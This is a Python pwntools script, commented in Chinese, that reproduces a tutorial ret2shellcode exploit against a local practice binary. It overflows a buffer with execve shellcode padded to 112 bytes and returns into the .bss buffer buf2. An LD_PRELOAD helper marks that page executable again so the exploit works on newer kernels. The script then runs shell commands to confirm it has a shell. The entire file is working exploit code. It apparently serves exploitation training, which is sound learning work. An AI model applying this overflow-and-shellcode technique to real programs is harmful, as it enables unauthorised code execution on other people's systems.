#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ret2shellcode 原教程方案复现（.bss 中的 buf2 作为可执行缓冲区）。

原方案：gets 读入 shellcode -> 程序 strncpy 复制到 .bss 的 buf2(0x804a080) ->
覆盖 main 返回地址为 buf2 -> 执行 shellcode。
新内核不再把可读写数据页自动映射为可执行（旧内核 READ_IMPLIES_EXEC 语义已变），
因此通过 LD_PRELOAD 构造器对 buf2 所在页调用 mprotect(PROT_EXEC)，恢复原环境的
页可执行语义；题目二进制与原始 exp 的利用思路均未修改。
"""
import os
import sys

from pwn import *

context.log_level = "info"
HERE = os.path.dirname(os.path.abspath(__file__))
BIN = os.path.normpath(os.path.join(HERE, "..", "bin", "ret2shellcode"))
PROBE = os.path.normpath(os.path.join(HERE, "..", "probe", "libbss_exec.so"))
BUF2 = 0x804A080


def main():
    if not os.path.exists(PROBE):
        sys.exit("missing probe: %s" % PROBE)
    io = process([BIN], env={"LD_PRELOAD": PROBE}, stderr=STDOUT)
    shellcode = asm(shellcraft.sh())
    payload = shellcode.ljust(112, b"A") + p32(BUF2)
    log.info("原题方案：shellcode(%d B) -> .bss buf2=0x%x -> ret buf2", len(shellcode), BUF2)
    io.sendline(payload)
    sleep(0.3)
    io.sendline(b"id; echo PWNED_LITERAL; pwd; exit")
    out = io.recvall(timeout=5)
    text = out.decode("utf-8", "replace")
    sys.stdout.buffer.write(out)
    sys.stdout.flush()
    ok = "PWNED_LITERAL" in text and "uid=" in text
    log.success("ret2shellcode 原方案（buf2 可执行）拿到 shell：%s", ok)
    sys.exit(0 if ok else 1)


if __name__ == "__main__":
    main()
